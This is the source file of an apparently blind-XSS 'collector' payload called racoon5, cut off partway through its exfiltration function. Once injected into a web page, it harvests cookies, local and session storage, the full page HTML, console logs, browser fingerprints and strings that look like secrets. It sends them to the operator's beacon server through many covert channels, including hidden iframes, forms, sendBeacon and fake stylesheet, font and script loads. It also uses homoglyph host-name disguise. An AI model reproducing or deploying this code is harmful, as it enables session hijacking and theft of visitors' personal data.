/*
 * racoon5 collector payload — readable source of truth.
 * Namespace: rac_* (canonical). The rac_* aliases in the helper block
 * keep original extension/custom code working.
 * Served payload is built from this file by ops/build-collector.php;
 * __RAC_*_JSON__ placeholders are replaced per payload by p.php.
 */
(function () {
  var script = document.currentScript;
  var BEACON = (script && script.src) ? new URL('beacon.php', script.src).href : __RAC_BEACON_JSON__;

  var sent = false;
  var spiderCount = 0;
  var cspPolicies = [];
  var cspViolations = [];
  var CONFIG = __RAC_CONFIG_JSON__;
  var CUSTOM_JS = __RAC_CUSTOM_JS_JSON__;
  var CUSTOM_JS_AFTER = __RAC_CUSTOM_JS_AFTER_JSON__;
  var TEST = __RAC_TEST_JSON__;

  var RAC_PID = __RAC_PID_JSON__;
  var RAC_BB = String(BEACON).replace(/beacon\.php(?:\?.*)?$/, '');
  var RAC_EXTRA = {};
  var RAC_VERSION = '1.0.0';

  // --- shortboost homoglyph (payload_racoon parity): client-side map/normalisasi ---
  var RAC_SHORTBOOST_MAP = (function(){ var MAP={"kcal":"㎉","viii":"ⅷ","bar":"㍴","cal":"㎈","cm2":"㎠","cm3":"㎤","dm2":"㍸","dm3":"㍹","erg":"㋍","fax":"℻","ffi":"ﬃ","ffl":"ﬄ","gal":"㏿","ghz":"㎓","gpa":"㎬","hpa":"㍱","iii":"ⅲ","khz":"㎑","km2":"㎢","km3":"㎦","kpa":"㎪","log":"㏒","ltd":"㋏","mhz":"㎒","mil":"㏕","mm2":"㎟","mm3":"㎣","mol":"㏖","mpa":"㎫","ppm":"㏙","ppv":"🅎","pte":"㉐","rad":"㎭","tel":"℡","thz":"㎔","vii":"ⅶ","xii":"ⅻ","10":"⑩","11":"⑪","12":"⑫","13":"⑬","14":"⑭","15":"⑮","16":"⑯","17":"⑰","18":"⑱","19":"⑲","20":"⑳","21":"㉑","22":"㉒","23":"㉓","24":"㉔","25":"㉕","26":"㉖","27":"㉗","28":"㉘","29":"㉙","30":"㉚","31":"㉛","32":"㉜","33":"㉝","34":"㉞","35":"㉟","36":"㊱","37":"㊲","38":"㊳","39":"㊴","40":"㊵","41":"㊶","42":"㊷","43":"㊸","44":"㊹","45":"㊺","46":"㊻","47":"㊼","48":"㊽","49":"㊾","50":"㊿","au":"㍳","bq":"㏃","cc":"㏄","cd":"㏅","cm":"㎝","da":"㍲","db":"㏈","dj":"🆐","dl":"㎗","dm":"㍷","dz":"ǳ","ev":"㋎","ff":"ﬀ","fi":"ﬁ","fl":"ﬂ","fm":"㎙","gb":"㎇","gy":"㏉","ha":"㏊","hg":"㋌","hp":"㏋","hv":"🅊","hz":"㎐","ii":"ⅱ","ij":"ĳ","in":"㏌","iu":"㍺","iv":"ⅳ","ix":"ⅸ","ka":"㎄","kb":"㎅","kg":"㎏","kk":"㏍","kl":"㎘","km":"㎞","kt":"㏏","kv":"㎸","kw":"㎾","lj":"ǉ","lm":"㏐","ln":"㏑","lx":"㏓","m2":"㎡","m3":"㎥","ma":"㎃","mb":"㎆","mc":"🅪","md":"🅫","mg":"㎎","ml":"㎖","mm":"㎜","mr":"🅬","ms":"㎳","mv":"㎷","mw":"㎽","na":"㎁","nf":"㎋","nj":"ǌ","nm":"㎚","no":"№","ns":"㎱","nv":"㎵","nw":"㎻","ov":"㍵","pa":"㎩","pc":"㍶","pf":"㎊","ph":"㏗","pm":"㏘","pr":"㏚","ps":"㎰","pv":"㎴","pw":"㎺","rs":"₨","sd":"🅌","sm":"℠","sr":"㏛","ss":"🅍","st":"ﬅ","sv":"㏜","tm":"™","vi":"ⅵ","wb":"㏝","wc":"🅏","wz":"🄮","xi":"ⅺ"}; return MAP; })();
  var RAC_SHORTBOOST_REV = (function(){ var r={},k; for(k in RAC_SHORTBOOST_MAP) if(Object.prototype.hasOwnProperty.call(RAC_SHORTBOOST_MAP,k)) r[RAC_SHORTBOOST_MAP[k]]=k; return r; })();
  function rac_shortboost(host) {
    host = String(host == null ? '' : host).toLowerCase();
    if (!host) return host;
    var keys = Object.keys(RAC_SHORTBOOST_MAP).sort(function(a,b){ return b.length - a.length || (a<b?-1:a>b?1:0); });
    for (var i=0;i<keys.length;i++){ var k=keys[i]; if(host.indexOf(k)!==-1) host = host.split(k).join(RAC_SHORTBOOST_MAP[k]); }
    return host;
  }
  function rac_unboost(host) {
    host = String(host == null ? '' : host);
    if (!host) return host;
    var out = '', i, ch;
    for (i=0;i<host.length;){
      var cp = host.codePointAt(i); ch = String.fromCodePoint(cp);
      out += RAC_SHORTBOOST_REV[ch] || ch;
      i += ch.length;
    }
    return out.toLowerCase();
  }
  function rac_shortboost_url(url) {
    try {
      var raw = String(url == null ? '' : url);
      var u = new URL(raw, (typeof location !== 'undefined' && location.href) ? location.href : undefined);
      var h = u.hostname;
      var b = rac_shortboost(h);
      if (!b || b === h) return raw;
      var hostPort = u.host;
      var boostedHostPort = b + (u.port ? ':' + u.port : '');
      var idx = raw.indexOf('//' + hostPort);
      if (idx !== -1) return raw.slice(0, idx + 2) + boostedHostPort + raw.slice(idx + 2 + hostPort.length);
      return u.protocol + '//' + boostedHostPort + u.pathname + u.search + u.hash;
    } catch (e) { return String(url == null ? '' : url); }
  }
  function rac_shortboost_origin() {
    try { return rac_shortboost(location.host || location.hostname || ''); } catch (e) { return ''; }
  }
  // Optional: boost transport host (explicit opt-in; off by default because DNS/route must accept it).
  if (typeof window !== 'undefined' && window.__RAC_SHORTBOOST_TRANSPORT__ === true) {
    try {
      var _burl = rac_shortboost_url(BEACON);
      var _bbb = rac_shortboost_url(RAC_BB);
      if (_burl) BEACON = _burl;
      if (_bbb) RAC_BB = _bbb;
    } catch (e) { }
  }
  function rac_tok(len) {
    var s = '', c = 'abcdefghijklmnopqrstuvwxyz0123456789', n = len || 32, i, a;
    try {
      if (window.crypto && window.crypto.getRandomValues) {
        a = new Uint8Array(n);
        window.crypto.getRandomValues(a);
        for (i = 0; i < n; i++) s += c.charAt(a[i] % 36);
        return s;
      }
    } catch (e) { }
    for (i = 0; i < n; i++) s += c.charAt(Math.floor(Math.random() * 36));
    return s;
  }
  // Persistent mode: keep a stable browser id across reloads (payload_racoon parity).
  var RAC_BID = (function () {
    if (!CONFIG.persistent) return rac_tok(16);
    var key = 'racoon_bid_' + RAC_PID;
    try {
      var v = localStorage.getItem(key);
      if (v && /^[a-z0-9]{8,32}$/.test(v)) return v;
      v = rac_tok(16);
      localStorage.setItem(key, v);
      return v;
    } catch (e) { return rac_tok(16); }
  })();
  // Console capture (payload_racoon parity) — helps session debugging.
  if (typeof console !== 'undefined' && !console.rac) {
    (function () {
      var types = ['log', 'error', 'warn'];
      function fmt(level, args) {
        var out = [];
        for (var i = 0; i < args.length; i++) {
          var v = args[i];
          if (typeof v === 'object' && v !== null) {
            try { out.push(JSON.stringify(v)); } catch (e) { out.push('[Object]'); }
          } else { out.push(String(v)); }
        }
        return '[' + (new Date()).toLocaleTimeString() + ' ' + level + '] ' + out.join(' ') + '\n';
      }
      console.rac = '';
      for (var t = 0; t < types.length; t++) {
        (function (name, level) {
          var orig = console[name];
          console[name] = function () {
            try { console.rac = (fmt(level, arguments) + console.rac).substring(0, 65536); } catch (e) { }
            try { return orig.apply(console, arguments); } catch (e) { }
          };
        })(types[t], types[t].toUpperCase());
      }
    })();
  }
  function rac_blen(v) {
    v = rac_n(v) + '';
    try { if (typeof Blob !== 'undefined') return new Blob([v]).size; } catch (e) { }
    return v.length;
  }
  function rac_n(r) { return void 0 !== r ? r : ''; }
  function rac_has(list, value) {
    for (var i = 0; i < list.length; i++) if (list[i] === value) return !0;
    return !1;
  }
  function rac_a(k, v) {
    var key;
    if (k && typeof k === 'object') {
      for (key in k) if (Object.prototype.hasOwnProperty.call(k, key)) RAC_EXTRA[key] = k[key];
    } else if (typeof k === 'string') {
      RAC_EXTRA[k] = v;
    }
    return RAC_EXTRA;
  }
  try {
    window.rac = { n: rac_n, has: rac_has, a: rac_a, version: RAC_VERSION, shortboost: rac_shortboost, unboost: rac_unboost, shortboost_url: rac_shortboost_url, shortboost_origin: rac_shortboost_origin, bid: RAC_BID, pid: RAC_PID, beacon: BEACON };
    window.rac_n = rac_n;
    window.rac_has = rac_has;
    window.rac_a = rac_a;
    window.rac_bc = rac_bc;
    window.rac_bid = RAC_BID;
    window.rac_bb = RAC_BB;
    window.rac_shortboost = rac_shortboost;
    window.rac_unboost = rac_unboost;
  } catch (e) { }

  document.addEventListener('securitypolicyviolation', function (e) {
    if (cspViolations.length >= 50) return;
    cspViolations.push({
      violatedDirective: e.violatedDirective || '',
      blockedURI: e.blockedURI || '',
      effectiveDirective: e.effectiveDirective || '',
      sourceFile: e.sourceFile || '',
      lineNumber: e.lineNumber || 0,
      sample: e.sample || ''
    });
  }, true);

  function pageMatches() {
    if (!CONFIG.pages.length) return true;
    var path = location.pathname;
    var href = location.href;
    return CONFIG.pages.some(function (p) {
      if (/^https?:\/\//i.test(p)) {
        try {
          var u = new URL(p, location.href);
          return u.origin === location.origin && u.pathname === path &&
            (u.search === location.search || p.indexOf('?') === -1);
        } catch (e) { return false; }
      }
      if (p.indexOf('*') !== -1) {
        try {
          var re = new RegExp('^' + p.replace(/[.+?^${}()|[\]\\]/g, '\\$&').replace(/\*/g, '.*') + '$');
          return re.test(path) || re.test(href);
        } catch (e) { return false; }
      }
      return path === p || href === p || href.indexOf(p.replace(/\/$/, '') + '/') === 0;
    });
  }

  function safe(fn, fallback) {
    try { return fn(); } catch (e) { return fallback; }
  }

  function parseBrowser(ua) {
    var name = '', version = '', os = '', vendor = '';
    var m;
    if ((m = ua.match(/Edg\/(\d+)/))) { name = 'Edge'; version = m[1]; }
    else if ((m = ua.match(/OPR\/(\d+)/))) { name = 'Opera'; version = m[1]; }
    else if ((m = ua.match(/Firefox\/(\d+)/))) { name = 'Firefox'; version = m[1]; }
    else if ((m = ua.match(/Chrome\/(\d+)/))) { name = 'Chrome'; version = m[1]; }
    else if ((m = ua.match(/Version\/(\d+).*Safari/))) { name = 'Safari'; version = m[1]; }
    else if (/MSIE |Trident/.test(ua)) { name = 'Internet Explorer'; }

    if (/iPhone|iPad|iPod/.test(ua)) os = 'iOS';
    else if (/Android/.test(ua)) os = 'Android';
    else if (/Windows/.test(ua)) os = 'Windows';
    else if (/Mac OS X|Macintosh/.test(ua)) os = 'macOS';
    else if (/CrOS/.test(ua)) os = 'ChromeOS';
    else if (/Linux/.test(ua)) os = 'Linux';

    if (/Google Inc\./.test(ua)) vendor = 'Google Inc.';
    else if (/Apple Computer/.test(ua)) vendor = 'Apple Computer';
    else if (/Mozilla/.test(ua)) vendor = 'Mozilla';

    return {name: name || 'Unknown', version: version, os: os, vendor: vendor, userAgent: ua};
  }

  function timezoneInfo() {
    var resolved = safe(function () { return Intl.DateTimeFormat().resolvedOptions(); }, {});
    var offset = -new Date().getTimezoneOffset();
    return {
      name: resolved.timeZone || '',
      offset: offset,
      locale: ((navigator.language || 'en').split('-')[0] || 'en')
    };
  }

  function screenInfo() {
    return {
      width: screen.width,
      height: screen.height,
      availWidth: screen.availWidth,
      availHeight: screen.availHeight,
      colorDepth: screen.colorDepth,
      pixelDepth: screen.pixelDepth,
      orientation: (screen.orientation && screen.orientation.type) || ''
    };
  }

  function viewportInfo() {
    return {
      width: window.innerWidth,
      height: window.innerHeight,
      devicePixelRatio: window.devicePixelRatio
    };
  }

  function capabilityInfo() {
    var probe = document.createElement('canvas');
    return {
      webgl: !!(window.WebGLRenderingContext && (probe.getContext('webgl') || probe.getContext('experimental-webgl'))),
      webgl2: !!(window.WebGL2RenderingContext && !!probe.getContext('webgl2')),
      webrtc: !!window.RTCPeerConnection,
      geolocation: !!(navigator.geolocation),
      notifications: !('Notification' in window),
      serviceWorker: !!(navigator.serviceWorker),
      webAssembly: !!window.WebAssembly,
      webSocket: !!window.WebSocket,
      fetch: !!window.fetch,
      crypto: !!(window.crypto && crypto.subtle)
    };
  }

  function hardwareInfo() {
    var conn = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
    return {
      concurrency: navigator.hardwareConcurrency || null,
      memory: navigator.deviceMemory || null,
      maxTouchPoints: navigator.maxTouchPoints || 0,
      connection: conn ? {
        effectiveType: conn.effectiveType || null,
        downlink: conn.downlink || null,
        rtt: conn.rtt || null,
        saveData: !!conn.saveData
      } : null
    };
  }

  function webglInfo() {
    return safe(function () {
      var canvas = document.createElement('canvas');
      var gl = canvas.getContext('webgl') || canvas.getContext('experimental-webgl');
      if (!gl) return null;
      var dbg = gl.getExtension('WEBGL_debug_renderer_info');
      var vendor = dbg ? gl.getParameter(dbg.UNMASKED_VENDOR_WEBGL) : gl.getParameter(gl.VENDOR);
      var renderer = dbg ? gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL) : gl.getParameter(gl.RENDERER);
      var lose = gl.getExtension('WEBGL_lose_context');
      if (lose) lose.loseContext();
      return {
        vendor: gl.getParameter(gl.VENDOR),
        renderer: gl.getParameter(gl.RENDERER),
        version: gl.getParameter(gl.VERSION),
        unmaskedVendor: vendor,
        unmaskedRenderer: renderer,
        maxTextureSize: gl.getParameter(gl.MAX_TEXTURE_SIZE)
      };
    }, null);
  }

  function fnv1a(str) {
    var h = 0x811c9dc5;
    for (var i = 0; i < str.length; i++) {
      h ^= str.charCodeAt(i);
      h = Math.imul(h, 0x01000193);
    }
    return h >>> 0;
  }

  function canvasFingerprint() {
    return safe(function () {
      var canvas = document.createElement('canvas');
      canvas.width = 240;
      canvas.height = 60;
      var ctx = canvas.getContext('2d');
      if (!ctx) return null;
      ctx.fillStyle = '#f00';
      ctx.fillRect(0, 0, 240, 60);
      ctx.fillStyle = '#0f0';
      ctx.font = '18px sans-serif';
      ctx.fillText('racoon 5', 8, 28);
      ctx.fillStyle = '#00f';
      ctx.beginPath();
      ctx.arc(180, 30, 18, 0, Math.PI * 2);
      ctx.fill();
      ctx.strokeStyle = '#fff';
      ctx.lineWidth = 2;
      ctx.strokeRect(4, 4, 232, 52);
      var data = ctx.getImageData(0, 0, 240, 60).data;
      var h = 2166136261;
      for (var i = 0; i < data.length; i += 17) {
        h ^= data[i];
        h = Math.imul(h, 16777619);
      }
      return (h | 0).toString();
    }, null);
  }

  function fontFingerprint() {
    return safe(function () {
      var fonts = [
        'Arial', 'Helvetica', 'Times New Roman', 'Courier New', 'Verdana', 'Georgia',
        'Comic Sans MS', 'Trebuchet MS', 'Arial Black', 'Impact', 'Lucida Console',
        'Courier', 'Palatino Linotype', 'Bookman Old Style', 'Times', 'Franklin Gothic Medium',
        'Segoe UI', 'Segoe UI Light', 'Segoe UI Semibold', 'Tahoma', 'Times New Roman',
        'Noto Sans', 'Noto Serif', 'Noto Sans Mono', 'Noto Color Emoji',
        'DejaVu Sans', 'DejaVu Serif', 'DejaVu Sans Mono', 'FreeSans', 'FreeSerif',
        'Open Sans', 'Roboto', 'Source Sans Pro', 'Fira Sans', 'Fira Code', 'Fira Mono',
        'Roboto Condensed', 'Roboto Black', 'Roboto Bold', 'Roboto Light', 'Roboto Medium',
        'Helvetica Neue', 'Arial Hebrew', 'Arial Unicode MS', 'SimSun', 'Microsoft YaHei',
        'NSimSun', 'PingFang SC', 'Hiragino Sans GB', 'Microsoft YaHei UI', 'Segoe UI Symbol',
        'EmojiOne Color', 'Noto Color Emoji', 'Apple Color Emoji', 'Segoe UI Emoji'
      ];
      var canvas = document.createElement('canvas');
      var ctx = canvas.getContext('2d');
      if (!ctx) return [];
      var sample = 'mmmmmmmmmm';
      var base = '16px sans-serif';
      var baseWidth = ctx.measureText ? (function () { ctx.font = base; return ctx.measureText(sample).width; })() : 0;
      return fonts.filter(function (font) {
        try {
          ctx.font = '16px "' + font + '", sans-serif';
          var w = ctx.measureText(sample).width;
          return Math.abs(w - baseWidth) > 0.5;
        } catch (e) { return false; }
      });
    }, []);
  }

  function securityScan() {
    return safe(function () {
      var forms = Array.from(document.forms || []);
      var nodes = Array.from(document.querySelectorAll(
        'link[rel=stylesheet][href], script[src], img[src], iframe[src], source[src], video[src], audio[src], embed[src], object[data]'
      ));
      var counts = {};
      nodes.forEach(function (el) {
        var url = el.getAttribute('src') || el.getAttribute('href') || el.getAttribute('data');
        if (!url) return;
        try {
          var host = new URL(url, location.href).host;
          if (host) counts[host] = (counts[host] || 0) + 1;
        } catch (e) {}
      });
      var thirdParty = Object.keys(counts).filter(function (host) {
        return host && host !== location.hostname && host !== location.host;
      });
      var cookies = document.cookie
        ? document.cookie.split(';').map(function (c) { return c.trim(); }).filter(Boolean)
        : [];
      var cookieVulns = [];
      cookies.forEach(function (cookie) {
        var name = cookie.split('=')[0];
        if (/^(session|token|auth|jwt|remember)/i.test(name)) {
          cookieVulns.push(name + ' (flags not readable via document.cookie)');
        }
      });
      var metaCsp = Array.from(document.querySelectorAll('meta[http-equiv="Content-Security-Policy"][content]'))
        .map(function (meta) { return meta.content; });
      cspPolicies = metaCsp;
      var vulnerabilities = [];
      if (location.protocol !== 'https:') vulnerabilities.push('Not using HTTPS');
      if (document.querySelector('iframe')) vulnerabilities.push('Page can be framed (clickjacking)');
      if (localStorage.length) vulnerabilities.push('LocalStorage: ' + localStorage.length + ' items');
      if (sessionStorage.length) vulnerabilities.push('Session Storage: ' + sessionStorage.length + ' items');
      if (metaCsp.length === 0) vulnerabilities.push('No Content-Security-Policy meta/header (header not accessible)');
      if (cookieVulns.length) vulnerabilities.push('Cookies without readable HttpOnly flag: ' + cookieVulns.length);

      var sensitiveData = (function () {
        var result = { inDOM: [], inComments: [] };
        var patterns = [
          { name: 'email', re: /\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}\b/g },
          { name: 'credit_card', re: /\b\d{4}[-\s]?\d{4}[-\s]?\d{4}[-\s]?\d{4}\b/g },
          { name: 'password', re: /password\s*[:=]\s*['"][^'"]+['"]/gi },
          { name: 'api_key', re: /api[_-]?key\s*[:=]\s*['"][^'"]+['"]/gi },
          { name: 'secret', re: /secret\s*[:=]\s*['"][^'"]+['"]/gi }
        ];
        try {
          var text = document.body ? (document.body.textContent || '') : '';
          patterns.forEach(function (p) {
            p.re.lastIndex = 0;
            var m = text.match(p.re);
            if (m) result.inDOM.push({ type: p.name, count: m.length });
          });
          if (document.body && typeof NodeFilter !== 'undefined' && document.createTreeWalker) {
            var walker = document.createTreeWalker(document.body, NodeFilter.SHOW_COMMENT, null, false);
            var comment;
            while ((comment = walker.nextNode())) {
              for (var i = 0; i < patterns.length; i++) {
                patterns[i].re.lastIndex = 0;
                if (patterns[i].re.test(comment.textContent)) {
                  result.inComments.push({ type: patterns[i].name, snippet: comment.textContent.substring(0, 100) });
                }
                patterns[i].re.lastIndex = 0;
              }
            }
          }
        } catch (e) { }
        return result;
      })();
      var jsContext = { globalVariables: [], frameworks: [], exposedAPIs: [] };
      try {
        var fwMap = {
          jQuery: window.jQuery || window.$,
          Angular: window.angular,
          React: window.React,
          Vue: window.Vue
        };
        for (var fw in fwMap) {
          if (Object.prototype.hasOwnProperty.call(fwMap, fw) && fwMap[fw]) jsContext.frameworks.push(fw);
        }
        var sensitiveRe = /password|token|key|secret|api|auth|session|admin/i;
        Object.keys(window).forEach(function (key) {
          if (sensitiveRe.test(key)) jsContext.globalVariables.push(key);
        });
        ['fetch', 'XMLHttpRequest', 'WebSocket', 'postMessage', 'localStorage', 'sessionStorage'].forEach(function (api) {
          if (window[api]) jsContext.exposedAPIs.push(api);
        });
      } catch (e) {
        jsContext.error = e && e.message ? e.message : String(e);
      }

      return {
        url: location.href,
        domain: location.hostname,
        protocol: location.protocol,
        securityHeaders: [],
        csp: {
          present: metaCsp.length > 0,
          policies: metaCsp,
          violations: cspViolations.slice(0, 50),
          weaknesses: metaCsp.length ? [] : ['No CSP found'],
          bypassTests: metaCsp.length ? [] : ['Inline script execution possible', 'eval() execution possible']
        },
        cookieAnalysis: {total: cookies.length, vulnerabilities: cookieVulns},
        vulnerabilities: vulnerabilities,
        jsContext: jsContext,
        sensitiveData: sensitiveData,
        formSecurity: {
          totalForms: forms.length,
          vulnerableForms: forms.slice(0, 50).map(function (form, index) {
            var issues = [];
            if (!form.action || form.action === location.href) issues.push('No apparent CSRF protection');
            if ((form.method || 'get').toLowerCase() === 'get') issues.push('GET form');
            return {
              index: index,
              action: form.action || '',
              method: (form.method || 'get').toLowerCase(),
              issues: issues
            };
          })
        },
        thirdPartyResources: {
          domains: thirdParty,
          resources: thirdParty.slice(0, 200).map(function (domain) { return {domain: domain}; }),
          tracking: thirdParty.filter(function (domain) {
            return /googletagmanager|google-analytics|facebook|doubleclick|hotjar|sentry/i.test(domain);
          })
        }
      };
    }, null);
  }

  function collectExtra() {
    var ext = CONFIG.extensions || null;
    var legacyAll = !ext && !!CONFIG.collect.extra;
    var wantPlatform = ext ? !!ext.platform : legacyAll;
    var wantEnhanced = ext ? !!ext.enhanced : legacyAll;
    var wantScanner = ext ? !!ext.scanner : legacyAll;
    if (!wantPlatform && !wantEnhanced && !wantScanner) return {};
    var ua = navigator.userAgent;
    var browser = parseBrowser(ua);
    var tz = timezoneInfo();
    var screenInfo_ = screenInfo();
    var viewport = viewportInfo();
    var capabilities = capabilityInfo();
    var hardware = hardwareInfo();
    var webgl = webglInfo();
    var canvas = canvasFingerprint();
    var fonts = fontFingerprint();
    var scan = wantScanner ? securityScan() : null;
    var injectedHeadersRaw = (typeof window !== 'undefined' && window.__RACOON_HEADERS__) ? window.__RACOON_HEADERS__ : null;
    var injectedHeaders = {};
    if (injectedHeadersRaw) {
      for (var hk in injectedHeadersRaw) {
        if (Object.prototype.hasOwnProperty.call(injectedHeadersRaw, hk)) {
          injectedHeaders[hk.toLowerCase()] = injectedHeadersRaw[hk];
        }
      }
    }
    var injectedCsp = injectedHeaders
      ? (injectedHeaders['content-security-policy'] || injectedHeaders['content-security-policy-meta'] || '')
      : '';

    if (injectedCsp) {
      cspPolicies = String(injectedCsp).split(' | ');
    }
    if (scan && scan.csp) {
      if (!injectedCsp) {
        cspPolicies = scan.csp.policies || cspPolicies;
      }
    }

    var extra = {};
    if (wantPlatform) {
      extra.platformInfo = {
        platform: safe(function () { return navigator.platform; }, '') || '',
        language: navigator.language || '',
        'cookies-enabled': navigator.cookieEnabled !== false,
        'do-not-track': navigator.doNotTrack || null,
        vendor: browser.vendor || '',
        'screen-width': screenInfo_.width,
        'screen-height': screenInfo_.height,
        'webgl-enabled': !!webgl,
        timezone: tz,
        'hardware-concurrency': navigator.hardwareConcurrency || null
      };
    }
    if (wantEnhanced) {
      extra.enhanced = {
        languages: navigator.languages || (navigator.language ? [navigator.language] : []),
        cookiesEnabled: navigator.cookieEnabled !== false,
        doNotTrack: navigator.doNotTrack || null,
        screen: screenInfo_,
        viewport: viewport,
        capabilities: capabilities,
        hardware: hardware,
        browser: browser,
        webglFingerprint: webgl,
        canvasFingerprint: canvas,
        fonts: fonts
      };
    }
    if (wantScanner) {
      extra.securityScan = scan;
      extra.scanCompleted = scan !== null;
      extra.scanVersion = '2.1';
    }
    extra.cspPolicies = cspPolicies.slice(0, 20);
    extra.cspViolations = cspViolations.slice(0, 50);
    return extra;
  }

  function cspText() {
    var policies = cspPolicies.length ? cspPolicies.join(' | ') : '';
    var violations = cspViolations.length ? ' | violations: ' + cspViolations.length : '';
    return (policies || 'No CSP meta') + violations;
  }

  function buildData() {
    var origin = location.origin;
    if (!origin || origin === 'null') {
      origin = location.protocol + '//';
    }

    var data = {
      pid: RAC_PID,
      bid: RAC_BID,
      rac_bid: RAC_BID,
      origin: origin,
      title: document.title,
      screen: screen.width + 'x' + screen.height,
      collect: CONFIG.collect,
      persistent: CONFIG.persistent,
      spider: CONFIG.spider,
      test: TEST,
      csp: '',
      headers: (typeof window !== 'undefined' && window.__RACOON_HEADERS__) ? window.__RACOON_HEADERS__ : null
    };

    if (CONFIG.collect.url) data.url = location.href;
    if (CONFIG.collect.referer) data.referer = document.referrer;
    if (CONFIG.collect.ua) data.ua = navigator.userAgent;
    if (CONFIG.collect.dom) data.dom = document.documentElement.outerHTML;
    if (CONFIG.collect.ls) data.ls = JSON.parse(JSON.stringify(localStorage));
    if (CONFIG.collect.ss) data.ss = JSON.parse(JSON.stringify(sessionStorage));
    if (CONFIG.collect.cookies) data.cookies = document.cookie || '';

    if (CONFIG.collect.extra || (CONFIG.extensions && (CONFIG.extensions.platform || CONFIG.extensions.enhanced || CONFIG.extensions.scanner))) {
      data.extra = collectExtra();
    }
    if (Object.keys(RAC_EXTRA).length) {
      data.extra = data.extra || {};
      for (var racKey in RAC_EXTRA) {
        if (Object.prototype.hasOwnProperty.call(RAC_EXTRA, racKey)) data.extra[racKey] = RAC_EXTRA[racKey];
      }
    }
    // Persistent parity (payload_racoon): expose console buffer + stable client id.
    if (CONFIG.persistent) {
      data.extra = data.extra || {};
      try { if (typeof console !== 'undefined' && console.rac) data.extra.console = String(console.rac).slice(0, 65536); } catch (e) { }
      data.extra.clientid = RAC_BID;
    }
    if (CONFIG.collect.csp) {
      if (!cspPolicies.length) {
        try {
          cspPolicies = Array.from(document.querySelectorAll('meta[http-equiv="Content-Security-Policy"][content]')).map(function (m) { return m.content; });
        } catch (e) { }
      }
      data.csp = cspText();
    } else if (data.extra && data.extra.csp) {
      data.extra.csp = { present: false, policies: [], violations: [], weaknesses: [], bypassTests: [] };
    }
    (CONFIG.nc || []).forEach(function (f) {
      if (data[f] === undefined) data[f] = 'Not collected';
    });
    return data;
  }

  function rac_bu(type, data) {
    var u = RAC_BB + 'p.php?slug=' + encodeURIComponent(RAC_PID) + '&kind=probe&probe=' + type + '&bid=' + RAC_BID;
    if (data) u += '&d=' + data;
    return u;
  }

  function rac_b64(s) {
    var c = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/', o = '', i = 0, n = s.length;
    while (i < n) {
      var a = s.charCodeAt(i++) & 255,
        b = i < n ? s.charCodeAt(i++) & 255 : NaN,
        d = i < n ? s.charCodeAt(i++) & 255 : NaN;
      o += c.charAt(a >> 2);
      o += c.charAt(((a & 3) << 4) | (isNaN(b) ? 0 : b >> 4));
      o += isNaN(b) ? '=' : c.charAt(((b & 15) << 2) | (isNaN(d) ? 0 : d >> 6));
      o += isNaN(d) ? '=' : c.charAt(d & 63);
    }
    return o;
  }

  function rac_bk(e) {
    try {
      var uri = rac_n(e && e.url);
      var cookies = ('' + rac_n(e && e.cookies)).slice(0, 1024);
      var enc = function (o) {
        var raw = unescape(encodeURIComponent(JSON.stringify(o)));
        var b = window.btoa ? window.btoa(raw) : rac_b64(raw);
        return b.replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
      };
      var build = function () {
        return enc({
          payload: '//' + location.host + '/p.php?slug=' + RAC_PID,
          origin: rac_n(e && e.origin),
          uri: uri,
          cookies: cookies
        });
      };
      var b = build();
      while (b.length > 2000 && uri.length) {
        uri = uri.slice(0, Math.max(0, uri.length - 256));
        b = build();
      }
      while (b.length > 2000 && cookies.length) {
        cookies = cookies.slice(0, Math.max(0, cookies.length - 256));
        b = build();
      }
      return b.length > 2000 ? '' : b;
    } catch (t) {
      return '';
    }
  }

  function rac_bf(u) {
    try {
      if (window.fetch) {
        fetch(u, { mode: 'no-cors', credentials: 'omit' }).then(function () { }, function () { });
      } else if (window.XMLHttpRequest) {
        var x = new XMLHttpRequest();
        x.open('GET', u, true);
        x.send(null);
      }
    } catch (t) { }
  }

  function rac_bc(e) {
    try {
      var d = rac_bk(e);

      try { rac_bf(rac_bu('img', d)); } catch (t) { }

      try {
        var cu = rac_bu('connect', d);
        if (navigator.sendBeacon) {
          navigator.sendBeacon(cu, '');
        } else {
          rac_bf(cu);
        }
      } catch (t) { }

      try {
        var l = document.createElement('link');
        l.rel = 'stylesheet';
        l.href = rac_bu('css', '');
        (document.head || document.documentElement).appendChild(l);
      } catch (t) { }

      try {
        var st = document.createElement('style');
        st.appendChild(document.createTextNode('@font-face{font-family:racb;src:url("' + rac_bu('font', '') + '")}'));
        (document.head || document.documentElement).appendChild(st);
      } catch (t) { }

      try {
        var sc = document.createElement('script');
        sc.src = rac_bu('script', '');
        (document.head || document.documentElement).appendChild(sc);
      } catch (t) { }

      try {
        var au = document.createElement('audio');
        au.src = rac_bu('media', '');
      } catch (t) { }

      try {
        var hide = function (n) {
          n.setAttribute('width', '0');
          n.setAttribute('height', '0');
          n.style.cssText = 'position:absolute;width:0;height:0;border:0;visibility:hidden';
          (document.body || document.documentElement).appendChild(n);
          setTimeout(function () { try { n.parentNode.removeChild(n); } catch (t) { } }, 5000);
        };
        var fr = document.createElement('iframe');
        fr.src = rac_bu('frame', '');
        hide(fr);
        var ob = document.createElement('object');
        ob.data = rac_bu('object', '');
        hide(ob);
      } catch (t) { }

      try {
        var pf = document.createElement('link');
        pf.rel = 'prefetch';
        pf.href = rac_bu('prefetch', '');
        (document.head || document.documentElement).appendChild(pf);
      } catch (t) { }

      try {
        var pl = document.createElement('link');
        pl.rel = 'preload';
        pl.as = 'image';
        pl.href = rac_bu('preload', '');
        (document.head || document.documentElement).appendChild(pl);
      } catch (t) { }

      try {
        if (window.EventSource) {
          var es = new EventSource(rac_bu('eventsource', ''));
          es.onerror = function () { try { es.close(); } catch (t) { } };
        }
      } catch (t) { }

      try {
        var fi = document.createElement('iframe');
        fi.name = 'racbf';
        fi.style.cssText = 'position:absolute;width:0;height:0;border:0;visibility:hidden';
        (document.body || document.documentElement).appendChild(fi);
        var fo = document.createElement('form');
        fo.method = 'get';
        fo.action = rac_bu('form', '');
        fo.target = 'racbf';
        var fdi = document.createElement('input');
        fdi.type = 'hidden';
        fdi.name = 'd';
        fdi.value = d;
        fo.appendChild(fdi);
        (document.body || document.documentElement).appendChild(fo);
        fo.submit();
